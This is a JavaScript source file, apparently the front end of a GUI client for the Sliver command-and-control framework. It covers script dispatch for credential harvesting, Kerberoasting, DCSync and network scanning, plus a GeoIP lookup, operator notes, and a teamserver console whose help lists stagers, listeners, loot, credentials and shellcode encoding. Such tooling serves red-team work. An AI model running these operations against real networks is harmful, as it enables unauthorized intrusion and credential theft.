          break;
        case 'ScriptHarvestCreds':
          result = await App().ScriptHarvestCreds(sid);
          break;
        case 'ScriptWinHarvestCreds':
          result = await App().ScriptWinHarvestCreds(sid);
          break;
        case 'ScriptKerberoast':
          result = await App().ScriptKerberoast(sid);
          break;
        case 'ScriptDCSync':
          result = await App().ScriptDCSync(sid);
          break;
        case 'ScriptNetworkScan':
          result = await App().ScriptNetworkScan(sid, pmap.subnet || '192.168.50', pmap.ports || '22 445 3306 2375 3000');
          break;
        case 'ScriptADEnum':
          result = await App().ScriptADEnum(sid);
          break;
        case 'ScriptWinLocalEnum':
          result = await App().ScriptWinLocalEnum(sid);
          break;
        default:
          result = { error: 'Unknown script: ' + method };
      }
    } catch (e) {
      result = { error: String(e) };
    }

    btnExec.disabled = false;
    if (result.error) {
      showGuiOutput(`[ERROR] ${result.error}\n\n${result.output || ''}`);
      out.style.color = 'var(--accent)';
    } else {
      if (result.output) showRawOutput(`[+] ${result.output}`);
      else showGuiOutput('[+] Done');
      out.style.color = 'var(--ok)';
      // Lineage is recorded per-method above (only for agent-deploying recipes),
      // using the correct {parentID, parentHost} record format. No catch-all here.
    }
    setTimeout(() => { out.style.color = ''; }, 5000);
    out.scrollTop = out.scrollHeight;
  });
}

function pinScripts() {
  hideModal();
  const id = '_scripts_dock';
  if (openTabs[id]) { activateTab(id); return; }
  openTabs[id] = { kind: 'dock' };
  document.getElementById('empty-interact')?.remove();
  const tab = document.createElement('button'); tab.className = 'interact-tab'; tab.dataset.tid = id;
  tab.innerHTML = `<span>Scripts</span><span class="close-x" data-cid="${id}">x</span>`;
  tab.addEventListener('click', e => { if (e.target.dataset.cid) closeTab(e.target.dataset.cid); else activateTab(id); });
  document.getElementById('interact-tabs').appendChild(tab);
  const panel = document.createElement('div'); panel.className = 'interact-panel'; panel.id = `ip-${id}`;
  panel.innerHTML = `<div style="overflow:auto;flex:1" id="scripts-dock-content">Loading Script Manager...</div>`;
  document.getElementById('interact-panels').appendChild(panel);
  activateTab(id);
  openScriptsPanel().then(() => {
    const modalBody = document.getElementById('modal-body');
    const dockContent = document.getElementById('scripts-dock-content');
    if (modalBody && dockContent) {
      const language = window.SliverI18n ? window.SliverI18n.getLanguage() : 'en';
      if (window.SliverI18n) window.SliverI18n.setLanguage('en', { syncBackend:false });
      dockContent.innerHTML = modalBody.innerHTML;
      if (window.SliverI18n) window.SliverI18n.setLanguage(language, { syncBackend:false });
      hideModal();
    }
  });
}
document.getElementById('modal-overlay').addEventListener('click', e => { if (e.target.id === 'modal-overlay') hideModal(); });
document.addEventListener('keydown', e => { if (e.key === 'Escape' && !document.querySelector('.ui-dialog-overlay')) hideModal(); });

// ── IP location lookup ─────────────────────────────────────────────────────
// Reads the Task 1 offline GeoIP APIs (GeoIPStatus / LookupIPLocation /
// ChooseGeoIPDatabase). No network requests are made; the database is a local
// MaxMind .mmdb chosen by the operator. A request token guards every render so
// a closed or re-opened modal can never be overwritten by an older response.
let geoIPState = null;      // { seq, ip } for the visible lookup, or null
let geoIPSequence = 0;      // monotonically increasing request token

const GEOIP_KIND_LABELS = {
  public: 'Public address',
  private: 'Private address',
  loopback: 'Loopback address',
  'link-local': 'Link-local address',
  multicast: 'Multicast address',
  unspecified: 'Unspecified address',
};

// Table-column lookups are cached by IP and limited to three concurrent MMDB
// reads. A refreshed agent list therefore reuses results instead of reopening
// the database every five seconds.
const geoIPColumnCache = new Map();   // ip -> { state: 'loading'|'ready'|'error', location?, message? }
const geoIPColumnPending = new Map();
const geoIPColumnWaiters = [];
let geoIPColumnActive = 0;
let geoIPColumnGeneration = 0;

function clearGeoIPColumnCache() {
  geoIPColumnGeneration++;
  geoIPColumnCache.clear();
  geoIPColumnPending.clear();
}

function geoIPColumnShort(location) {
  if (!location) return 'Unavailable';
  if (location.kind && location.kind !== 'public') return GEOIP_KIND_LABELS[location.kind] || 'Special-use address';
  if (!location.found) return 'Unknown';
  const country = location.country || location.countryCode || '';
  const place = location.city || location.region || '';
  return [country, place].filter(Boolean).join(' · ') || 'Unknown';
}

function geoIPColumnCell(ip, remoteAddress) {
  if (!isGeoIPAddress(ip)) return '<td class="geoip-location-cell" data-no-i18n>—</td>';
  const entry = geoIPColumnCache.get(ip);
  if (!entry) scheduleGeoIPColumn(ip);
  const state = entry ? entry.state : 'loading';
  let text = '…';
  let raw = false;
  if (state === 'error') text = 'Unavailable';
  else if (state === 'ready') {
    const location = entry.location;
    if (location && location.kind && location.kind !== 'public') {
      text = GEOIP_KIND_LABELS[location.kind] || 'Special-use address';
    } else if (!location || !location.found) {
      text = 'Unknown';
    } else {
      text = geoIPColumnShort(location);
      raw = true;
    }
  }
  const title = state === 'error' ? entry.message : (state === 'ready' ? geoIPColumnShort(entry.location) : 'Looking up IP location…');
  const content = raw ? `<span data-no-i18n>${esc(text)}</span>` : esc(text);
  return `<td class="geoip-location-cell"><button class="geoip-loc-btn" type="button" data-ip="${esc(ip)}"${raw ? ' data-no-i18n' : ''} title="${esc(title)}">${content}</button></td>`;
}

let geoIPColumnRenderQueued = false;
function queueGeoIPColumnRender() {
  if (geoIPColumnRenderQueued) return;
  geoIPColumnRenderQueued = true;
  const run = () => {
    geoIPColumnRenderQueued = false;
    renderTable();
  };
  if (typeof queueMicrotask === 'function') queueMicrotask(run);
  else run();
}

function scheduleGeoIPColumn(ip) {
  if (geoIPColumnCache.has(ip) || geoIPColumnPending.has(ip)) return;
  const generation = geoIPColumnGeneration;
  const promise = (async () => {
    while (geoIPColumnActive >= 3) await new Promise(resolve => geoIPColumnWaiters.push(resolve));
    geoIPColumnActive++;
    try {
      const location = await App().LookupIPLocation(ip);
      if (generation === geoIPColumnGeneration) geoIPColumnCache.set(ip, { state: 'ready', location });
    } catch (error) {
      if (generation === geoIPColumnGeneration) geoIPColumnCache.set(ip, { state: 'error', message: geoIPErrorText(error) });
    } finally {
      geoIPColumnActive--;
      const next = geoIPColumnWaiters.shift();
      if (next) next();
      if (generation === geoIPColumnGeneration) geoIPColumnPending.delete(ip);
      queueGeoIPColumnRender();
    }
  })();
  geoIPColumnPending.set(ip, promise);
}

// ipFromRemoteAddress extracts the target host from Sliver remoteAddress forms:
// "1.2.3.4:443", "[2001:db8::1]:443", bare IPv6, and HTTP proxy beacon
// "tcp(1.2.3.4:5678)->5.6.7.8".
function ipFromRemoteAddress(remoteAddress) {
  let address = String(remoteAddress == null ? '' : remoteAddress).trim();
  if (!address) return '';
  const proxied = /^tcp\([^)]*\)->(.+)$/.exec(address);
  if (proxied) address = proxied[1].trim();
  if (!address) return '';
  if (address.startsWith('[')) {
    const end = address.indexOf(']');
    if (end > 1) return address.slice(1, end);
  }
  if ((address.match(/:/g) || []).length === 1) return address.split(':')[0];
  return address;
}

const GEOIP_IPV4 = /^(?:(?:25[0-5]|2[0-4]\d|1\d\d|[1-9]?\d)\.){3}(?:25[0-5]|2[0-4]\d|1\d\d|[1-9]?\d)$/;

// isGeoIPAddress distinguishes real IPv4/IPv6 addresses from DNS "n/a" or hostnames
// so the lookup entry point is only offered for addresses the backend can parse.
function isGeoIPAddress(value) {
  if (!value) return false;
  let address = value;
  const zoneAt = address.lastIndexOf('%');
  if (zoneAt >= 0) {
    // RFC 4007 scoped IPv6 (fe80::1%eth0): accept only a legal non-empty zone
    // suffix. Zones are meaningless for IPv4, so never allow one there.
    if (!/^[A-Za-z0-9._~-]+$/.test(address.slice(zoneAt + 1))) return false;
    address = address.slice(0, zoneAt);
    if (!address.includes(':')) return false;
  }
  if (GEOIP_IPV4.test(address)) return true;
  if (!address.includes(':')) return false;
  let text = address;
  const lastColon = text.lastIndexOf(':');
  if (text.slice(lastColon + 1).includes('.')) {
    if (!GEOIP_IPV4.test(text.slice(lastColon + 1))) return false;
    text = `${text.slice(0, lastColon + 1)}0:0`;
  }
  if (!/^[0-9a-fA-F:.]+$/.test(text)) return false;
  const halves = text.split('::');
  if (halves.length > 2) return false;
  const groups = part => part ? part.split(':') : [];
  const all = [...groups(halves[0]), ...groups(halves[1] || '')];
  if (!all.every(group => /^[0-9a-fA-F]{1,4}$/.test(group))) return false;
  return halves.length === 1 ? all.length === 8 : all.length < 8;
}

function geoIPErrorText(err) {
  if (err == null) return '';
  const message = typeof err === 'string' ? err : (err.message || err.error || String(err));
  return String(message).trim().replace(/^Error:\s*/, '');
}

const GEOIP_CANCEL_MESSAGES = new Set(['geoip database selection canceled', '已取消选择 geoip 数据库']);
function geoIPSelectionCanceled(err) {
  return GEOIP_CANCEL_MESSAGES.has(geoIPErrorText(err).toLowerCase());
}

function geoIPValue(value) {
  const text = value == null ? '' : String(value).trim();
  return text || null;
}

function geoIPCoordinates(location) {
  if (!location || location.latitude == null || location.longitude == null) return null;
  const latitude = Number(location.latitude), longitude = Number(location.longitude);
  if (!Number.isFinite(latitude) || !Number.isFinite(longitude)) return null;
  return `${latitude}, ${longitude}`;
}

function geoIPRow(label, value, mono) {
  const unknown = value == null || value === '';
  const cls = `geoip-value${mono ? ' geoip-mono' : ''}${unknown ? ' geoip-unknown' : ''}`;
  return `<div class="geoip-row"><span class="geoip-label">${esc(label)}</span><span class="${cls}">${esc(unknown ? 'Unknown' : value)}</span></div>`;
}

function geoIPHead(ip, kind) {
  const badge = kind
    ? `<span class="geoip-badge geoip-kind-${esc(kind)}">${esc(GEOIP_KIND_LABELS[kind] || 'Special-use address')}</span>`
    : '';
  return `<div class="geoip-head"><span class="geoip-ip">${esc(ip)}</span>${badge}</div>`;
}

const GEOIP_SOURCE_LABELS = {
  environment: 'Environment override',
  saved: 'Saved configuration',
};

const GEOIP_DOWNLOADS = [
  {
    title: 'DB-IP City Lite',
    note: 'Free, direct download',
    url: 'https://db-ip.com/db/download/ip-to-city-lite',
  },
  {
    title: 'MaxMind GeoLite2 City',
    note: 'Free account required',
    url: 'https://dev.maxmind.com/geoip/geolite2-free-geolocation-data/',
  },
];

function geoIPOpenExternal(url) {
  if (!/^https:\/\//.test(url)) return;
  try {
    if (window.runtime && typeof window.runtime.BrowserOpenURL === 'function') {
      window.runtime.BrowserOpenURL(url);
      return;
    }
    if (typeof window.open === 'function') window.open(url, '_blank', 'noopener,noreferrer');
  } catch (_) { /* A failed external open must not break the lookup modal. */ }
}

function geoIPDownloadGuide(open) {
  const downloads = GEOIP_DOWNLOADS.map(item => `
    <div class="geoip-download">
      <div class="geoip-download-copy"><strong>${esc(item.title)}</strong><span>${esc(item.note)}</span></div>
      <a class="geoip-download-link" href="${esc(item.url)}" target="_blank" rel="noreferrer" data-geoip-external="${esc(item.url)}">Open download page</a>
      <code data-no-i18n>${esc(item.url)}</code>
    </div>`).join('');
  return `<details class="geoip-guide"${open ? ' open' : ''}>
    <summary>IP database download &amp; usage</summary>
    <div class="geoip-guide-body">
      <p class="geoip-guide-title">Free databases (choose one)</p>
      <div class="geoip-downloads">${downloads}</div>
      <p class="geoip-guide-title">Usage</p>
      <ol class="geoip-steps">
        <li>Download the City database: GeoLite2-City.mmdb or dbip-city-lite-YYYY-MM.mmdb.</li>
        <li>If the file is .gz or .zip, extract it to get the .mmdb file.</li>
        <li>Click Choose database or Change database, then select the .mmdb file.</li>
      </ol>
      <p class="geoip-note">Lookups run locally; IP addresses are not uploaded. Changing the database refreshes cached IP columns automatically.</p>
    </div>
  </details>`;
}

function geoIPDatabaseMarkup(status) {
  const configured = !!(status && status.configured);
  const available = !!(status && status.available);
  let rows = '';
  if (!configured) rows += geoIPRow('Status', 'Not configured');
  const source = GEOIP_SOURCE_LABELS[status && status.source];
  if (source) rows += geoIPRow('Database source', source);
  if (available) {
    rows += geoIPRow('Database type', geoIPValue(status.databaseType));
    rows += geoIPRow('Build time', geoIPValue(status.buildTime), true);
  }
  if (status && status.path) rows += geoIPRow('Database path', status.path, true);
  return `<div class="geoip-db"><div class="geoip-db-title">IP database</div><div class="geoip-grid">${rows}</div>${geoIPDownloadGuide(!configured || !available)}</div>`;
}

function geoIPActions(status) {
  const configured = !!(status && status.configured);
  const available = !!(status && status.available);
  const retry = configured
    ? '<button id="geoip-retry-btn" class="btn small" type="button">Retry</button>'
    : '';
  const choose = available
    ? '<button id="geoip-choose-btn" class="btn small" type="button">Change database</button>'
    : '<button id="geoip-choose-btn" class="btn small accent" type="button">Choose database</button>';
  const ordered = available ? retry + choose : choose + retry;
  return `<div class="geoip-actions">${ordered}</div>`;
}

function geoIPPublicMarkup(location) {
  return `<div class="geoip-grid">
    ${geoIPRow('Country', geoIPValue(location.country))}
    ${geoIPRow('Country code', geoIPValue(location.countryCode), true)}
    ${geoIPRow('Region', geoIPValue(location.region))}
    ${geoIPRow('Region code', geoIPValue(location.regionCode), true)}
    ${geoIPRow('City', geoIPValue(location.city))}
    ${geoIPRow('Coordinates', geoIPCoordinates(location), true)}
    ${geoIPRow('Time zone', geoIPValue(location.timezone), true)}
  </div>`;
}

function geoIPLoadingMarkup(ip) {
  return `${geoIPHead(ip)}<div class="geoip-loading" role="status">Looking up location…</div>`;
}

// geoIPMarkup builds the modal body for one settled lookup result.
function geoIPMarkup(state, status, location, error) {
  const kind = location && location.kind;
  let html = geoIPHead(state.ip, kind);
  const unconfigured = !status || !status.configured;
  const available = !!(status && status.available);

  if (error) {
    const message = (status && status.error) || error;
    if (status == null || status.error || !unconfigured) html += `<div class="geoip-alert" role="alert">${esc(message)}</div>`;
    html += geoIPDatabaseMarkup(status);
    html += geoIPActions(status);
  } else if (!location) {
    html += `<div class="geoip-alert" role="alert">${esc('No location data was returned.')}</div>`;
    html += geoIPDatabaseMarkup(status);
    html += geoIPActions(status);
  } else if (kind && kind !== 'public') {
    html += `<p class="geoip-hint">Local or special-use addresses are classified without a database lookup.</p>`;
    html += `<div class="geoip-grid">${geoIPRow('Address type', GEOIP_KIND_LABELS[kind] || 'Special-use address')}</div>`;
    html += geoIPDatabaseMarkup(status);
    if (status && status.configured) html += geoIPActions(status);
  } else if (!location.found) {
    html += `<div class="geoip-alert">${esc('No location data for this address in the database.')}</div>`;
    html += geoIPDatabaseMarkup(status);
    html += geoIPActions(status);
  } else {
    html += geoIPPublicMarkup(location);
    html += geoIPDatabaseMarkup(status);
    html += geoIPActions(status);
  }
  html += '<div id="geoip-error" class="geoip-alert geoip-action-error hidden" role="alert"></div>';
  return html;
}

function geoIPRender(state, seq, status, location, error) {
  if (geoIPState !== state || seq !== geoIPSequence) return;
  const content = document.getElementById('geoip-content');
  if (!content || content.dataset.geoipSeq !== String(seq)) return;
  content.innerHTML = geoIPMarkup(state, status, location, error);
  const retry = document.getElementById('geoip-retry-btn');
  if (retry) retry.addEventListener('click', () => geoIPRetry(state));
  const choose = document.getElementById('geoip-choose-btn');
  if (choose) choose.addEventListener('click', () => geoIPChoose(state));
  if (typeof content.querySelectorAll === 'function') {
    content.querySelectorAll('[data-geoip-external]').forEach(link => {
      link.addEventListener('click', event => {
        event.preventDefault();
        geoIPOpenExternal(link.dataset.geoipExternal || link.getAttribute('href'));
      });
    });
  }
}

async function geoIPLoad(state) {
  const seq = state.seq;   // immutable token: a retry/re-open must win over this request
  let status = null, location = null, error = '';
  try {
    status = await App().GeoIPStatus();
  } catch (err) {
    error = geoIPErrorText(err);
  }
  if (!error) {
    try {
      location = await App().LookupIPLocation(state.ip);
    } catch (err) {
      error = geoIPErrorText(err);
    }
  }
  geoIPRender(state, seq, status, location, error);
}

function geoIPRetry(state) {
  if (geoIPState !== state) return;
  const content = document.getElementById('geoip-content');
  if (!content) return;
  state.seq = ++geoIPSequence;
  content.dataset.geoipSeq = String(state.seq);
  content.innerHTML = geoIPLoadingMarkup(state.ip);
  geoIPLoad(state);
}

async function geoIPChoose(state) {
  const button = document.getElementById('geoip-choose-btn');
  if (button) button.disabled = true;
  try {
    await App().ChooseGeoIPDatabase();
  } catch (err) {
    if (geoIPState !== state || state.seq !== geoIPSequence) return;
    if (geoIPSelectionCanceled(err)) {
      if (button) button.disabled = false;
      return;   // Cancel is an ordinary operator choice, not an error.
    }
    const box = document.getElementById('geoip-error');
    if (box) {
      box.textContent = geoIPErrorText(err);
      box.classList.remove('hidden');
    }
    if (button) button.disabled = false;
    return;
  }
  if (geoIPState !== state || state.seq !== geoIPSequence) return;
  clearGeoIPColumnCache();
  if (typeof renderTable === 'function') renderTable();
  geoIPRetry(state);
}

function geoIPDismiss() {
  geoIPState = null;
  geoIPSequence++;
}

function openGeoIPLookup(remoteAddress) {
  const ip = ipFromRemoteAddress(remoteAddress);
  if (!ip) {
    toast('err', 'No remote address for this agent.');
    return;
  }
  if (!isGeoIPAddress(ip)) {
    toast('err', 'Invalid IP address.');
    return;
  }
  const state = { seq: ++geoIPSequence, ip };
  geoIPState = state;
  openViewPanel('_geoip', 'IP Location',
    `<div id="geoip-content" class="geoip" data-geoip-seq="${state.seq}" role="region" aria-live="polite" aria-label="IP location result">${geoIPLoadingMarkup(ip)}</div>`);
  const content = document.getElementById('geoip-content');
  if (content) content.dataset.geoipSeq = String(state.seq);
  geoIPLoad(state);
}

document.getElementById('ctx-ip-location').addEventListener('click', () => {
  if (activeCtxAgent) openGeoIPLookup(activeCtxAgent.obj.remoteAddress);
});

// ── End of IP location lookup ──────────────────────────────────────────────

// ── Operator notes (per agent, in-memory) ───────────────────────────────────
document.getElementById('notes-btn').addEventListener('click', openNotes);
function openNotes() {
  if (!activeInteractId) return toast('info', 'Open an agent first (double-click a session/beacon)');
  const t = openTabs[activeInteractId], o = t && t.obj;
  const title = `Notes — ${o ? (o.hostname || o.id.slice(0,8)) : activeInteractId}`;
  openViewPanel('_notes', title,
    `<p style="color:var(--muted);font-size:12px;margin-bottom:8px">Notes are per-agent, saved locally per teamserver, and restored on reconnect. Auto-saved as you type.</p>
     <textarea id="notes-area" class="notes-area" placeholder="Credentials found, next steps, IOCs, todo...">${esc(notesMap[activeInteractId] || '')}</textarea>`);
  const ta = document.getElementById('notes-area');
  ta.addEventListener('input', () => { notesMap[activeInteractId] = ta.value; markNoted(activeInteractId); saveState(); });
  setTimeout(() => ta.focus(), 30);
}
// markNoted adds a small dot to a tab that has notes.
function markNoted(id) {
  const tab = document.querySelector(`.interact-tab[data-tid="${id}"] span`);
  if (tab && notesMap[id] && notesMap[id].trim() && !tab.textContent.startsWith('•')) tab.textContent = '• ' + tab.textContent;
}

// ── Server console (teamserver commands, pinned like the event log) ──────────
const SERVER_HELP = `Server console — runs teamserver commands (NOT on a target).
  help                     this help
  version                  teamserver version
  sessions                 list sessions
  beacons                  list beacons
  jobs | listeners         list active listeners
  jobs kill <id>           kill a listener/job
  operators | players      list operators
  loot [rm <id> | rename <id> <name> | fetch <id>]   list / remove / rename / view loot
  hosts [rm <id> | iocs <host-id> | ioc-rm <ioc-id>]   list / inspect / remove hosts and host IOCs
  creds [add <u> <p> | rm <id>]   list / add / remove credentials
  builds                   list implant builds
  regenerate <name>        re-download a previous build
  profiles                 list implant profiles
  websites [rm <name>]     list / remove hosted websites
  canaries                 list DNS canaries (tripwires)
  stager <host> <port> <profile>   start a TCP stager listener
  use <id-prefix>          interact with a session/beacon
  c2profiles               list HTTP C2 profiles
  c2profile <name>         view a full HTTP C2 profile (JSON)
  c2profile edit <name>    open the HTTP C2 profile editor
  c2profile new            create a new HTTP C2 profile
  certificates | ca        list issued / CA certificates
  compiler                 teamserver build capabilities
  builders                 external build servers
  traffic-encoders         list WASM traffic encoders
  shellcode-encoders       list shellcode encoders
  armory                   list available armory packages
  armory install <name>    install an armory package
  armory remove <name>     remove an armory package
  shellcode-rdi <dll> <func> [args]   convert a DLL to shellcode (sRDI)
  shellcode-encode <bin> [arch] [iter]   encode shellcode (shikata-ga-nai)
  monitor [start|stop|list|add <type> <key>|del <id>]  threat-monitoring
  website add|update <site> <web-path> <local-file> | rm <site> <web-path>
  pivots | pivot-graph     show the pivot (peer) topology
  wg-client-config         generate a WireGuard client config
  wg-unique-ip             allocate a unique WireGuard peer IP
  creds [add|rm|update <id> <plain>|sniff <hash>|get <id>]   credential store
  restart-jobs <id...>     restart listener jobs
  rename <id> <name>       rename a session
  kill-session <id>        kill a session
  kill-beacon <id>         remove a beacon
  mtls [port]              start an mTLS listener (default 8443)
  http [port]              start an HTTP listener (default 80)
  https [port]             start an HTTPS listener (default 443)
  dns <domain...>          start a DNS listener
  wg [port] [nport] [key]  start a WireGuard listener
  clear                    clear this console`;

function pinServerConsole() {
  const id = '_server_dock';
  if (openTabs[id]) { activateTab(id); return; }
  openTabs[id] = { kind: 'dock' };
  document.getElementById('empty-interact')?.remove();
  const tab = document.createElement('button'); tab.className = 'interact-tab'; tab.dataset.tid = id;
  tab.innerHTML = `<span>Server</span><span class="close-x" data-cid="${id}">x</span>`;
  tab.addEventListener('click', e => { if (e.target.dataset.cid) closeTab(e.target.dataset.cid); else activateTab(id); });
  document.getElementById('interact-tabs').appendChild(tab);
  const panel = document.createElement('div'); panel.className = 'interact-panel'; panel.id = `ip-${id}`;
  panel.innerHTML = `<div class="console-out" id="sc-out"><span class="info">Sliver server console — type 'help'. These commands run on the teamserver.\n</span></div>
    <div class="console-in"><span class="console-prompt">sliver &gt; </span><input class="console-input" id="sc-inp" placeholder="server command..." autocomplete="off"/></div>`;
  document.getElementById('interact-panels').appendChild(panel);
  const inp = document.getElementById('sc-inp');
  const hist = []; let hi = -1;
  inp.addEventListener('keydown', e => {
    if (e.key === 'Enter') { const v = inp.value.trim(); inp.value = ''; hi = -1; if (v) { hist.unshift(v); runServerCmd(v); } }
    if (e.key === 'ArrowUp') { if (hi < hist.length-1) { hi++; inp.value = hist[hi]; } e.preventDefault(); }
    if (e.key === 'ArrowDown') { if (hi > 0) { hi--; inp.value = hist[hi]; } else { hi = -1; inp.value = ''; } e.preventDefault(); }
  });
  activateTab(id);
}
function appendServer(text, cls, raw = false) {
  const o = document.getElementById('sc-out'); if (!o) return;
  const s = document.createElement('span'); s.className = cls || 'out'; s.textContent = text + '\n';
  if (raw) s.dataset.noI18n = '';
  o.appendChild(s); o.scrollTop = o.scrollHeight;
}
function appendPivotGraph(graph) {
  const o = document.getElementById('sc-out'); if (!o) return;
  const block = document.createElement('span'); block.className = 'info';
  const walk = (node, depth) => {
    const line = document.createElement('span');
    line.appendChild(document.createTextNode('  '.repeat(depth)));
    const rawName = node.hostname || node.name;
    if (rawName) {
      const raw = document.createElement('span'); raw.dataset.noI18n = 'true'; raw.textContent = rawName;
      line.appendChild(raw);
    } else {
      line.appendChild(document.createTextNode('peer '));
      const raw = document.createElement('span'); raw.dataset.noI18n = 'true'; raw.textContent = node.peerId;
      line.appendChild(raw);
    }
    line.appendChild(document.createTextNode('\n'));
    block.appendChild(line);
    (node.children || []).forEach(child => walk(child, depth + 1));
  };
  graph.forEach(node => walk(node, 0));
  o.appendChild(block); o.scrollTop = o.scrollHeight;
}
async function runServerCmd(raw) {
  const parts = tok(raw), cmd = (parts[0]||'').toLowerCase(), args = parts.slice(1);
  appendServer(raw, 'cmd');
  try {
    switch (cmd) {
      case 'help': return appendServer(SERVER_HELP, 'info');
      case 'clear': { const o = document.getElementById('sc-out'); if (o) o.innerHTML = ''; return; }
      case 'version': { const v = await App().GetVersion(); return appendServer(`Sliver v${v.major}.${v.minor}.${v.patch}  ${v.os}/${v.arch}  (${v.compiled||''})`, 'info'); }
      case 'sessions': {
        const s = await App().ListSessions(); if (!s.length) return appendServer('no sessions', 'info');
        let o = 'ID           HOST                 USER                 OS/ARCH\n';
        s.forEach(x => o += `${x.id.slice(0,12).padEnd(13)}${(x.hostname||'').slice(0,20).padEnd(21)}${(x.username||'').slice(0,20).padEnd(21)}${x.os}/${x.arch}\n`);
        return appendServer(o.trimEnd(), 'info');
      }
      case 'beacons': {
        const b = await App().ListBeacons(); if (!b.length) return appendServer('no beacons', 'info');
        let o = 'ID           HOST                 USER                 INTERVAL\n';
        b.forEach(x => o += `${x.id.slice(0,12).padEnd(13)}${(x.hostname||'').slice(0,20).padEnd(21)}${(x.username||'').slice(0,20).padEnd(21)}${fmtDur(x.interval)}\n`);
        return appendServer(o.trimEnd(), 'info');
      }
      case 'jobs': case 'listeners': {
        if (args[0] === 'kill') { await App().KillJob(parseInt(args[1])); return appendServer(`[+] job ${args[1]} killed`, 'ok'); }
        const j = await App().ListJobs(); if (!j.length) return appendServer('no active jobs', 'info');
        let o = 'ID    NAME       PROTO   PORT\n';
        j.forEach(x => o += `${String(x.id).padEnd(6)}${(x.name||'').padEnd(11)}${(x.protocol||'').padEnd(8)}${x.port||''}\n`);
        return appendServer(o.trimEnd(), 'info');
      }
      case 'operators': case 'players': {
        const ops = await App().ListOperators(); if (!ops.length) return appendServer('no operators', 'info');
        return appendServer(ops.map(o => `${o.online?'[online] ':'[offline]'} ${o.name}`).join('\n'), 'info');
      }
      case 'loot': {
        if (args[0] === 'rm') { await App().DeleteLoot(args[1]); return appendServer(`[+] loot ${args[1]} removed`, 'ok'); }
        if (args[0] === 'rename') { if (args.length < 3) return appendServer('usage: loot rename <id> <new-name>', 'err'); await App().RenameLoot(args[1], args.slice(2).join(' ')); return appendServer('[+] loot renamed', 'ok'); }
        if (args[0] === 'fetch') { if (!args[1]) return appendServer('usage: loot fetch <id>', 'err'); const item = await App().FetchLoot(args[1]); return appendServer(formatLootPreview(item), 'out', true); }
        const l = await App().GetLoot(); if (!l.length) return appendServer('loot store empty', 'info');
        return appendServer(l.map(x => `${x.id.slice(0,12)}  ${(x.type||'').padEnd(10)} ${x.name}`).join('\n'), 'out');
      }
      case 'builds': { const b = await App().GetBuildHistory(); if (!b.length) return appendServer('no builds', 'info'); return appendServer(b.map(x => `${(x.name||'').padEnd(24)} ${x.goos}/${x.goarch} ${x.format}`).join('\n'), 'out'); }
      case 'profiles': { const p = await App().ListImplantProfiles(); if (!p.length) return appendServer('no profiles', 'info'); return appendServer(p.map(x => `${(x.name||'').padEnd(20)} ${x.goos}/${x.goarch} ${x.c2Url||''}`).join('\n'), 'out'); }
      case 'use': {
        if (!args[0]) return appendServer('usage: use <id-prefix>', 'err');
        const all = [...allSessions.map(s => ({kind:'session',obj:s})), ...allBeacons.map(b => ({kind:'beacon',obj:b}))];
        const m = all.find(a => a.obj.id.startsWith(args[0]));
        if (!m) return appendServer(`no session/beacon matching ${args[0]}`, 'err');
        openInteract(m.kind, m.obj); return appendServer(`[+] interacting with ${m.obj.hostname}`, 'ok');
      }
      case 'mtls': { await App().StartMTLSListener({host:'0.0.0.0',port:parseInt(args[0])||8443}); return appendServer(`[+] mTLS listener started on :${parseInt(args[0])||8443}`, 'ok'); }
      case 'http': { await App().StartHTTPListener({host:'0.0.0.0',port:parseInt(args[0])||80,secure:false}); return appendServer(`[+] HTTP listener started on :${parseInt(args[0])||80}`, 'info'); }
      case 'https': { await App().StartHTTPListener({host:'0.0.0.0',port:parseInt(args[0])||443,secure:true}); return appendServer(`[+] HTTPS listener started on :${parseInt(args[0])||443}`, 'info'); }
      case 'dns': { if (!args.length) return appendServer('usage: dns <domain...>', 'err'); await App().StartDNSListener({domains:args}); return appendServer(`[+] DNS listener for ${args.join(', ')}`, 'info'); }
      case 'wg': case 'wireguard': { await App().StartWGListener({port:parseInt(args[0])||53,nPort:parseInt(args[1])||8888,keyPort:parseInt(args[2])||1337}); return appendServer(`[+] WireGuard listener started`, 'info'); }
      case 'kill-session': case 'rm-session': { if (!args[0]) return appendServer('usage: kill-session <id-prefix>', 'err'); const s = allSessions.find(x => x.id.startsWith(args[0])); if (!s) return appendServer('no matching session', 'err'); await App().KillSession(s.id); return appendServer(`[+] killed session ${s.hostname}`, 'info'); }
      case 'kill-beacon': case 'rm-beacon': { if (!args[0]) return appendServer('usage: kill-beacon <id-prefix>', 'err'); const b = allBeacons.find(x => x.id.startsWith(args[0])); if (!b) return appendServer('no matching beacon', 'err'); await App().KillBeacon(b.id); return appendServer(`[+] removed beacon ${b.hostname}`, 'info'); }
      case 'rename': { if (args.length < 2) return appendServer('usage: rename <session-id-prefix> <new-name>', 'err'); const s = allSessions.find(x => x.id.startsWith(args[0])); if (!s) return appendServer('no matching session', 'err'); await App().RenameSession(s.id, args.slice(1).join(' ')); refreshAgents(); return appendServer('[+] renamed', 'info'); }
      case 'c2profiles': { const p = await App().ListC2Profiles(); if (!p.length) return appendServer('no HTTP C2 profiles', 'info'); return appendServer(p.map(x => x.name).join('\n'), 'out'); }
      case 'certificates': case 'certs': {
        const c = await App().ListCertificates(); if (!c.length) return appendServer('no certificates', 'info');
        let o = 'CN                             TYPE            KEYALG     EXPIRES\n';
        c.forEach(x => o += `${(x.cn||'').slice(0,30).padEnd(31)}${(x.type||'').padEnd(16)}${(x.keyAlgorithm||'').padEnd(11)}${x.validExpiry||''}\n`);
        return appendServer(o.trimEnd(), 'info');
      }
      case 'compiler': case 'compiler-info': {
        const c = await App().GetCompilerInfo();
        let o = `server: ${c.goos}/${c.goarch}\ncross-compilers: ${(c.crossCompilers||[]).join(', ')||'none'}\ntargets:\n`;
        (c.targets||[]).forEach(t => o += `  ${t.goos}/${t.goarch} (${t.format})\n`);
        return appendServer(o.trimEnd(), 'info');
      }
      case 'builders': {
        const b = await App().ListBuilders(); if (!b.length) return appendServer('no external builders registered', 'info');
        return appendServer(b.map(x => `${(x.name||'').padEnd(20)} ${x.goos}/${x.goarch}  op=${x.operatorName}  [${x.templates}]`).join('\n'), 'out');
      }
      case 'traffic-encoders': { const t = await App().ListTrafficEncoders(); return appendServer(t.length ? t.join('\n') : 'no traffic encoders', t.length?'out':'info'); }
      case 'shellcode-encoders': { const s = await App().ListShellcodeEncoders(); return appendServer(s.length ? s.join('\n') : 'no shellcode encoders', s.length?'out':'info'); }
      case 'armory': {
        const sub = (args[0]||'').toLowerCase();
        if (sub === 'install') {
          if (!args[1]) return appendServer('usage: armory install <name>', 'err');
          appendServer(`[*] installing ${args[1]}...`, 'info');
